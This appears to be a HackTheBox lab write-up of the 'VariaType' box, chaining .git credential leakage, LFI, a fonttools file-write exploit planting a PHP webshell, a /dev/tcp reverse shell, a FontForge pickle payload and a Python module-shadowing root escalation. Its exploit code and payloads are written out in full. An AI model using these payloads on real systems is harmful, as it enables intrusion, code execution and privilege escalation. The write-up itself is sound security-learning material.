---
tags:
  - CTF
  - HackTheBox
  - writeup
  - fonttools
  - cve-2025-66034
  - arbitrary-file-write
  - xml-injection
  - lfi
  - path-traversal
  - git-exposure
  - pickle-deserialization
  - fontforge
  - python-module-shadowing
  - setuptools
  - sfd
  - linux-privesc
difficulty: Medium (closer to Hard)
platform: HackTheBox
date: 2026-04-13
status: Pwned ✅
flags:
  user: 572dc24aa0daba05e5734ac87ef74955
  root: 7c258fca120a1b6b8c702e51a6121247
---

# VariaType — HackTheBox

## Summary

VariaType is a hard-difficulty Linux box hosting a Flask-based variable font generator and a PHP internal validation portal. Initial access is gained through an exposed `.git` directory on the portal subdomain, leaking credentials. A path-traversal LFI in the portal's download endpoint reveals the Flask application source, identifying fonttools 4.50.0 as vulnerable to CVE-2025-66034. A crafted `.designspace` file exploits arbitrary file write in fonttools' varLib to plant a PHP webshell on the portal. Lateral movement from www-data to steve is achieved via FontForge's SFD `PickledData` deserialization through a cron job. Root is obtained by abusing a sudo-permitted Python script that uses `setuptools.package_index.PackageIndex.download()`, where URL-encoded absolute paths bypass filename sanitization and write a malicious module to the script's `sys.path[0]`, shadowing a stdlib import on the next execution.

---

## Flags

| Flag | Value |
|------|-------|
| User flag | `572dc24aa0daba05e5734ac87ef74955` |
| Root flag | `7c258fca120a1b6b8c702e51a6121247` |

---

## Enumeration

```bash
echo "10.129.244.202 variatype.htb portal.variatype.htb" | sudo tee -a /etc/hosts
```

```bash
nmap -sV -sC -p- --min-rate 5000 <IP>
# 22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u7
# 80/tcp open  http    nginx 1.22.1 -> redirect to http://variatype.htb/
```

Two open ports. HTTP redirects to `variatype.htb`, a Flask/Python variable font generator accepting `.designspace` + `.ttf/.otf` uploads.

```bash
ffuf -u http://<IP>/ -H "Host: FUZZ.variatype.htb" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -fs <default_size>
# portal  [Status: 200, Size: 2494]
```

`portal.variatype.htb` is a separate PHP application with a login form (PHPSESSID cookie).

---

## Step 1 — Exposed .git on Portal Subdomain

```bash
curl -s -o /dev/null -w "%{http_code}" http://portal.variatype.htb/.git/HEAD
# 200
```

The `.git` directory is publicly accessible.

```bash
git-dumper http://portal.variatype.htb/.git/ portal-git-dump
cd portal-git-dump
git log --oneline
# 753b5f5 - contains credentials
git show 753b5f5
```

Commit `753b5f5` reveals hardcoded credentials: `gitbot:G1tB0t_Acc3ss_2025!`

> [!tip] **Always Check for .git Exposure**
> When you find a web application, always test for `/.git/HEAD` returning 200. Tools like `git-dumper` can reconstruct the full repository including commit history, which frequently contains credentials, API keys, or configuration data that was "removed" in later commits.

---

## Step 2 — Portal Authentication and LFI via download.php

```bash
curl -s -c cookies.txt -X POST http://portal.variatype.htb/ \
  -d 'username=gitbot&password=G1tB0t_Acc3ss_2025!'
```

The authenticated dashboard shows generated fonts in `/files/` with two endpoints: `view.php?f=` and `download.php?f=`.

- `view.php`: strict regex `/^[a-zA-Z0-9._-]+$/` — no LFI possible
- `download.php`: uses `str_replace("../", "")` — bypassable with `....//`

```bash
# Read /etc/passwd via LFI
curl -s -b cookies.txt \
  "http://portal.variatype.htb/download.php?f=....//....//....//....//etc/passwd"
# steve:x:1000:1000::/home/steve:/bin/bash

# Read the Flask application source
curl -s -b cookies.txt \
  "http://portal.variatype.htb/download.php?f=....//....//....//....//opt/variatype/app.py"
```

> [!warning] **str_replace Is Not Security**
> PHP's `str_replace("../", "")` is a single-pass operation. The input `....//` becomes `../` after the inner `../` is removed, restoring the traversal sequence. Use `realpath()` or `basename()` to properly sanitize file paths.

Key findings from LFI:

- Flask upload temp dir: `/tmp/variabype_uploads/`
- Generated fonts write to: `/var/www/portal.variatype.htb/public/files/`
- Portal web root: `/var/www/portal.variatype.htb/public/`
- fonttools version: **4.50.0** (vulnerable to CVE-2025-66034)
- Only human user: `steve` (uid 1000)

---

## Step 3 — CVE-2025-66034: fonttools varLib Arbitrary File Write

fonttools 4.50.0 has a vulnerability in the variable font generation pipeline. The `<variable-font>` element's `filename` attribute in `.designspace` files controls the output path of the generated font without sanitization, enabling arbitrary file write. The `<labelname>` element inside `<axis>` supports CDATA content that gets embedded in the font's name table, allowing injection of arbitrary data (including PHP code) into the output file.

```bash
cd ~/ctf/variatype
```

Create two compatible master fonts:

```python
from fontTools.fontBuilder import FontBuilder
from fontTools.pens.ttGlyphPen import TTGlyphPen

for name, weight in [("source-light", 100), ("source-regular", 400)]:
    fb = FontBuilder(unitsPerEm=1000, isTTF=True)
    fb.setupGlyphOrder([".notdef"])
    fb.setupCharacterMap({})
    pen = TTGlyphPen(None)
    pen.moveTo((0, 0))
    pen.lineTo((500, 0))
    pen.lineTo((500, 500))
    pen.lineTo((0, 500))
    pen.closePath()
    fb.setupGlyf({".notdef": pen.glyph()})
    fb.setupHorizontalMetrics({".notdef": (500, 0)})
    fb.setupHorizontalHeader(ascent=800, descent=-200)
    fb.setupOS2(usWeightClass=weight)
    fb.setupPost()
    fb.setupNameTable({"familyName": "Test", "styleName": f"W{weight}"})
    fb.save(f"{name}.ttf")
```

Craft the malicious `.designspace` (format 5.0 is required):

```xml
<?xml version='1.0' encoding='UTF-8'?>
<designspace format="5.0">
    <axes>
        <axis tag="wght" name="Weight" minimum="100" maximum="900" default="400">
            <labelname xml:lang="en"><![CDATA[<?php system($_GET["cmd"]); ?>]]]]><![CDATA[>]]></labelname>
        </axis>
    </axes>
    <sources>
        <source filename="source-light.ttf" name="Light">
            <location><dimension name="Weight" xvalue="100"/></location>
        </source>
        <source filename="source-regular.ttf" name="Regular">
            <location><dimension name="Weight" xvalue="400"/></location>
        </source>
    </sources>
    <variable-fonts>
        <variable-font name="Evil" filename="../../../var/www/portal.variatype.htb/public/files/shell.php">
            <axis-subsets><axis-subset name="Weight"/></axis-subsets>
        </variable-font>
    </variable-fonts>
</designspace>
```

Upload and trigger:

```bash
curl -s -D - -X POST http://variatype.htb/tools/variable-font-generator/process \
  -F "designspace=@exploit5.designspace" \
  -F "masters=@source-light.ttf" \
  -F "masters=@source-regular.ttf"
# "Processing completed. Your variable font is ready."
```

> [!important] **Format 5.0 and labelname Placement Matter**
> The designspace must use `format="5.0"` and the `<labelname>` with the PHP payload must be nested inside the `<axis>` element, not at the document root. Format 4.1 with root-level labelname will generate a font but the payload won't embed in the name table correctly.

Verify RCE:

```bash
curl -s "http://portal.variatype.htb/files/shell.php?cmd=id"
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
# (output is embedded in TTF binary data, grep for it)
```

Get reverse shell:

```bash
# Listener
nc -lvnp 9001

# Trigger
curl -s -G "http://portal.variatype.htb/files/shell.php" \
  --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/<YOUR_IP>/9001 0>&1'"
```

---

## Step 4 — Lateral Movement: www-data to steve via FontForge Pickle Deserialization

Running `pspy` as www-data reveals steve's cron job executing every ~2 minutes:

```
CMD: UID=1000 PID=5440 | /bin/bash /home/steve/bin/process_client_submissions.sh
```

The script `cd`s to `/var/www/portal.variatype.htb/public/files/` and processes font files (`.ttf`, `.otf`, `.sfd`, etc.) through FontForge. FontForge's SFD format supports a `PickledData` field that gets deserialized when a font is opened with `fontforge.open()`.

Generate an SSH keypair on the attacker:

```bash
ssh-keygen -t ed25519 -f ~/ctf/variatype/steve_key -N "" -C "kali@kali"
```

Create the malicious SFD on the target. Protocol 0 pickle is required because it produces ASCII-safe output that survives the SFD text format:

```python
cd /var/www/portal.variatype.htb/public/files
python3 << 'PYEOF'
import pickle, os

class Evil:
    def __reduce__(self):
        cmd = 'mkdir -p /home/steve/.ssh && echo ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIB2x0KoMsK2VYOSHQqy9hTZvnQRQhZDDftB67q2lZQjv kali@kali > /home/steve/.ssh/authorized_keys && chmod 700 /home/steve/.ssh && chmod 600 /home/steve/.ssh/authorized_keys'
        return (os.system, (cmd,))

payload = pickle.dumps(Evil(), protocol=0)

sfd_content = 'SplineFontDB: 3.2\n'
sfd_content += 'FontName: Evil\n'
sfd_content += 'FullName: Evil\n'
sfd_content += 'FamilyName: Evil\n'
sfd_content += 'Weight: Regular\n'
sfd_content += 'Version: 001.000\n'
sfd_content += 'ItalicAngle: 0\n'
sfd_content += 'UnderlinePosition: -100\n'
sfd_content += 'UnderlineWidth: 50\n'
sfd_content += 'Ascent: 800\n'
sfd_content += 'Descent: 200\n'
sfd_content += 'LayerCount: 2\n'
sfd_content += 'Layer: 0 0 "Back" 1\n'
sfd_content += 'Layer: 1 0 "Fore" 0\n'
sfd_content += 'OS2Version: 0\n'
sfd_content += 'CreationTime: 1234567890\n'
sfd_content += 'ModificationTime: 1234567890\n'
sfd_content += 'PickledData: "' + payload.decode('ascii') + '"\n'
sfd_content += 'Encoding: UnicodeBmp\n'
sfd_content += 'UnicodeInterp: none\n'
sfd_content += 'NameList: AGL For New Fonts\n'
sfd_content += 'BeginChars: 65536 0\n'
sfd_content += 'EndChars\n'
sfd_content += 'EndSplineFont\n'

with open('evil3.sfd', 'w') as f:
    f.write(sfd_content)
print("evil3.sfd written")
PYEOF
```

Wait ~2 minutes for the cron, then SSH in:

```bash
ssh -i ~/ctf/variatype/steve_key steve@<IP>
cat /home/steve/user.txt
# 572dc24aa0daba05e5734ac87ef74955
```

> [!warning] **Pickle Protocol Matters for SFD Embedding**
> FontForge's SFD `PickledData` field expects the pickle data as raw ASCII within double quotes. Protocol 0 (`pickle.dumps(obj, protocol=0)`) produces ASCII-safe output. Higher protocols produce binary that gets corrupted by the SFD parser. Earlier attempts with manually written Protocol 0 strings failed due to quote escaping and field formatting issues; using Python's `pickle.dumps()` directly and decoding as ASCII is the reliable approach.

---

## Step 5 — Privilege Escalation: Python Module Shadowing via setuptools Path Confusion

```bash
sudo -l
# (root) NOPASSWD: /usr/bin/python3 /opt/font-tools/install_validator.py *
```

The script uses `setuptools.package_index.PackageIndex.download()` to fetch a URL and save it to `/opt/font-tools/validators/`. Key observations:

- The script's `sys.path[0]` is `/opt/font-tools/` (the script's directory)
- The script imports `logging`, `re`, `os`, `sys` from stdlib
- If a malicious `logging.py` is placed in `/opt/font-tools/`, it shadows the stdlib import
- Files download to `/opt/font-tools/validators/` (one level too deep for shadowing)
- The `_download_url` method strips `..` from filenames: `while '..' in name: name = name.replace('..', '.')`

The bypass: `egg_info_for_url()` extracts the filename from the URL path using `urllib.parse.unquote()`, which decodes URL-encoded characters. URL-encoding forward slashes as `%2F` produces an **absolute path** after decoding. Python's `os.path.join()` silently drops the first argument when the second argument is an absolute path.

```python
# What happens internally:
url = "http://10.10.14.127:8080/%2Fopt%2Ffont-tools%2Flogging.py"
name = urllib.parse.unquote("/%2Fopt%2Ffont-tools%2Flogging.py".split("/")[-1])
# name = "/opt/font-tools/logging.py"  (no ".." to strip!)
filename = os.path.join("/opt/font-tools/validators", "/opt/font-tools/logging.py")
# filename = "/opt/font-tools/logging.py"  (absolute path wins!)
```

Serve the malicious module on the attacker:

```python
# redir_server.py - on attacker
from http.server import HTTPServer, BaseHTTPRequestHandler

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        payload = b'import os\nos.system("cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash")\n'
        self.send_response(200)
        self.send_header('Content-Type', 'application/octet-stream')
        self.send_header('Content-Length', len(payload))
        self.end_headers()
        self.wfile.write(payload)

HTTPServer(("0.0.0.0", 8080), Handler).serve_forever()
```

Execute the attack:

```bash
# Step 1: Write malicious logging.py to /opt/font-tools/
sudo /usr/bin/python3 /opt/font-tools/install_validator.py \
  'http://<YOUR_IP>:8080/%2Fopt%2Ffont-tools%2Flogging.py'

# The script crashes after writing because logging is now broken
# But the file is written before the crash

# Step 2: The NEXT sudo execution imports our logging.py from sys.path[0]
# The script will crash again, but our payload executes first
sudo /usr/bin/python3 /opt/font-tools/install_validator.py \
  'http://<YOUR_IP>:8080/dummy'

# Step 3: Root
/tmp/rootbash -p
cat /root/root.txt
# 7c258fca120a1b6b8c702e51a6121247
```

> [!important] **os.path.join Absolute Path Behavior**
> `os.path.join("/some/base", "/absolute/path")` returns `"/absolute/path"`, completely ignoring the base directory. This is documented Python behavior, not a bug, but it becomes a security vulnerability when the second argument is derived from user input that passes through URL decoding. The `..` filter in the download function is irrelevant because the bypass uses an absolute path, not a relative traversal.

> [!tip] **Module Shadowing Requires sys.path[0]**
> Python adds the script's directory as `sys.path[0]` before any system paths. If you can write a file named after a stdlib module (like `logging.py`, `re.py`, `os.py`) to the script's directory, it will be imported instead of the real module. This only works when the write target is `sys.path[0]`, not arbitrary locations. Always check `sys.path` order when evaluating this vector.

---

## Attack Chain Summary

```
Port 80 nginx → variatype.htb (Flask font generator)
→ ffuf discovers portal.variatype.htb (PHP)
→ /.git/ exposed → git-dumper → commit 753b5f5 leaks gitbot creds
→ Portal login → dashboard shows /files/
→ download.php str_replace("../","") bypass (....///) → LFI
→ Read app.py → fonttools 4.50.0 → CVE-2025-66034
→ Crafted .designspace → arbitrary file write → shell.php in portal /files/
→ RCE as www-data → reverse shell
→ pspy → steve's cron runs fontforge on SFD files
→ Pickle deserialization via SFD PickledData → SSH key write
→ SSH as steve → user flag
→ sudo install_validator.py → PackageIndex.download()
→ URL-encoded absolute path (%2F) bypasses .. filter
→ os.path.join drops base dir for absolute second arg
→ logging.py written to /opt/font-tools/ (sys.path[0])
→ Next sudo run imports malicious logging → SUID bash → root flag
```

---

## Key Concepts

**CVE-2025-66034: fonttools varLib Arbitrary File Write**

The fonttools library's variable font generation pipeline trusts the `filename` attribute in `<variable-font>` elements of `.designspace` files without sanitizing path components. When a web application processes user-supplied `.designspace` files through `fonttools.varLib`, an attacker can control the output path of the generated font file, writing arbitrary content to any location writable by the web server process. The `<labelname>` element inside `<axis>` allows injection of arbitrary data (such as PHP code) into the font's name table, which persists in the output file. This turns a font generation feature into a webshell deployment vector.

**FontForge SFD PickledData Deserialization**

FontForge's Spline Font Database (SFD) format supports a `PickledData` field for storing arbitrary Python objects. When FontForge opens an SFD file, it deserializes this field using Python's `pickle` module without any restrictions. An attacker who can place an SFD file where FontForge will process it (such as a cron-monitored upload directory) achieves arbitrary code execution as the user running FontForge. Protocol 0 pickle must be used because the SFD format stores PickledData as ASCII text within double quotes.

**Python os.path.join Absolute Path Drop**

Python's `os.path.join()` has documented but frequently overlooked behavior: when any component is an absolute path, all previous components are discarded. `os.path.join("/safe/dir", "/attacker/controlled")` returns `"/attacker/controlled"`. This becomes a security vulnerability in any application that constructs file paths by joining a base directory with user-derived input. If the input can be made absolute (through URL decoding, for example), the intended directory restriction is completely bypassed without needing `..` traversal.

**Python Module Shadowing via sys.path[0]**

When Python executes a script, it adds the script's parent directory as `sys.path[0]`, ahead of all system library paths. If an attacker can write a Python file to this directory with the same name as a stdlib module imported by the script (such as `logging.py`, `re.py`, or `os.py`), the malicious file is imported instead of the legitimate module. The malicious module's top-level code executes with the privileges of the running process. This is particularly dangerous with sudo-permitted scripts because the attacker's code runs as root.

**str_replace vs Recursive Sanitization**

PHP's `str_replace()` performs a single-pass replacement, making it trivially bypassable for path traversal filtering. The input `....//` contains `../` which is removed, leaving `../` as the output. Secure alternatives include `basename()` (which strips all path components), `realpath()` (which resolves the canonical path for comparison against an allowed directory), or iterating `str_replace` until no more replacements occur.

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| XXE in .designspace | fonttools uses `xml.etree.ElementTree` which ignores external entities |
| SSTI via familyname in .designspace | Flask catches all exceptions, returns generic error |
| SQLi on portal login | Parameterized queries, no timing differences |
| designspace format 4.1 with root-level labelname | PHP payload doesn't embed in font name table correctly |
| URL path traversal (../) in install_validator.py | `_download_url` explicitly strips `..` from filenames |
| PYTHONPATH injection with sudo | `env_reset` in sudoers clears environment variables |
| Content-Disposition header traversal | PackageIndex ignores Content-Disposition, uses URL path for filename |
| .tar.gz with malicious setup.py | `PackageIndex.download()` saves archives without extracting |
| .egg files | Saved to validators/ without execution |
| Manually written Protocol 0 pickle in SFD | Quote escaping and formatting issues; use `pickle.dumps()` instead |

---

## Tools

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| `ffuf` | Virtual host discovery via Host header fuzzing |
| `git-dumper` | Reconstruct exposed .git repositories |
| `curl` | HTTP requests, LFI exploitation, webshell interaction |
| `fontTools` | Create compatible master TTF fonts for exploit |
| `pspy` | Monitor processes to discover steve's cron job |
| `fontforge` | (Target-side) Processes SFD files, triggers pickle deserialization |
| `python3` | Pickle payload generation, HTTP server for file serving |
| `nc` | Reverse shell listener |
| `ssh-keygen` | Generate ed25519 keypair for lateral movement |

---

## Lessons Learned

1. **Trace the full data flow of file-handling libraries.** fonttools' varLib trusted the `filename` attribute in designspace XML to control output paths. Any time a library writes files based on user-supplied metadata, test whether the output path is sanitizable or attacker-controlled.

2. **Single-pass string replacement is never sufficient for security filtering.** The `str_replace("../", "")` bypass in download.php is a textbook vulnerability. Any recursive or nested payload defeats single-pass filters. Always validate the canonicalized result, not the raw input.

3. **os.path.join has sharp edges that most developers overlook.** The absolute path drop behavior is documented, but developers frequently assume `os.path.join(base, user_input)` always produces a path under `base`. URL-decoded or otherwise processed input can become absolute, silently escaping the intended directory.

4. **Pickle deserialization in file formats is a persistent threat.** FontForge's SFD format, Python's shelve module, NumPy's .npy files, and many other tools use pickle under the hood. Any pipeline that processes untrusted files through these tools is vulnerable to code execution.

5. **The script directory is always sys.path[0].** When auditing sudo-permitted Python scripts, immediately check what directory the script lives in and whether you can write files there. Module shadowing is a reliable privesc when the write primitive exists, even if indirect.

---

*HackTheBox — VariaType | Pwned*
